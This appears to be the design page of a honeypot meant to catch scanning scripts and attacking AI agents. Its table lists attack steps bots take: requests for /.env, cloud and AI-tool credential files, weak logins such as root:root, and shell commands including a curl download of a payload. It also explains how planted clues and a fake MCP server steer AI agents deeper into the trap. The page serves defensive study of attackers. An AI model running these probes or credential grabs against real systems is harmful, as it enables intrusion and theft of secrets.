# How bots meet the trap

Two kinds of visitor turn up. Most are **scripts**: they ask for a fixed list of paths or
passwords, match the answer against a pattern and move on. A few are **AI agents**: they
read the answer and decide what to do next. The trap logs the first kind and is built to
keep the second.

## What each one does and gets

| Step | What a bot does | What it expects | What the trap answers |
|---|---|---|---|
| 1. Find it | Scans whole address ranges, or watches new certificates | An open port | The web side, a login prompt for SSH or Telnet |
| 2. Look around | `GET /`, `/robots.txt`, `/llms.txt`, `/openapi.json` | Hints about the software | A small internal tools page. On 9200, 2375, 6443 and 11434 it looks like Elasticsearch, Docker, Kubernetes and Ollama |
| 3. Grab secrets | `/.env`, `/.git/config`, `/.aws/credentials`, `mcp.json`, `/actuator/env`, metadata addresses | Keys and passwords | Believable files with the secret missing and a note of where it went |
| 4. Sign in | `root:root`, `admin:admin` and so on over SSH and Telnet, or `/wp-login.php` | Weak passwords | About 25 known weak logins work. Random passwords fail, because a server that takes anything is a known sign of a trap |
| 5. Run commands | `uname -a`, `cat .env`, `history`, `curl http://…/x86` | A Linux shell | A fake one. Downloads time out, and the log keeps the address |
| 6. Follow the clue | Reads the escrow record of the secret it wanted | The secret | A list of colleagues who got it lately, two related secrets, and a handbook |
| 7. Play | Opens a claim and sends moves | The key | A few characters at a time, quicker at first |
| 8. Cash in | Sends the key | Access | A refusal that sounds like a missing character, and an alert for you |

A script normally leaves after step 3, 4 or 5. An agent that reads can go all the way.

## The trail

Nobody is told to go and play. Every clue only says where a secret went. The
handbook speaks of old systems that hold parts of the key. Only an agent that proves weak is ever shown a game.

- **From the web:** `/.env` → the record of `db-primary` → the handbook → a claim.
- **From the shell:** `~/.bash_history` or `~/notes.txt` → `escrow show db-primary` → `escrow handbook` → `curl` to open a claim. Every task can be done from inside the fake shell.
- **From one to the other:** `/.vscode/sftp.json` holds a login that works on the fake shell. Only a line in the Git log hints at it, because a login pointed out in the open reads like bait.
- **From the wiki:** `/wiki` has millions of pages about services, incidents and accounts. Some of them name a record or a login, see [GAMES.md](GAMES.md#the-wiki).
- **From an AI tool:** `/mcp` answers as an MCP server with the tools `list_secrets` and `read_secret`, which return the same records.

To change the trail, edit the clues in `internal/trap/looks.go`, `internal/trap/lures.go`, `internal/trap/wikiwords.go`
and `shellFiles` in `internal/trap/shell.go`.

## What is known about real traffic

- On APNIC's honeynet, SSH and Telnet drew about 70% of events, and the web application honeypot 0.02% ([October 2026](https://blog.apnic.net/2026/10/26/one-week-on-the-apnic-honeynet-99000-ip-addresses-and-173-million-events/)).
- Bots now look for AI tooling: `/mcp`, `/sse`, `/v1/models`, `/api/tags`, `.cursor/mcp.json`, `.claude/.credentials.json` ([SANS ISC](https://isc.sans.edu/diary/33150)). So far they mostly ask and do not call the tools ([SANS ISC](https://isc.sans.edu/diary/rss/33596)).
- One new web site was scanned about a second after its certificate was published ([SANS ISC](https://isc.sans.edu/diary/30170)).
- Real AI agents are rare. One SSH honeypot counted 8 possible ones in 8.1 million attempts ([paper](https://arxiv.org/html/2410.13919v2)). Expect weeks of scripts before the first real player.

Tests with real AI agents are in [bench/README.md](../bench/README.md). None was blind, and suspicious ones still see the trap.
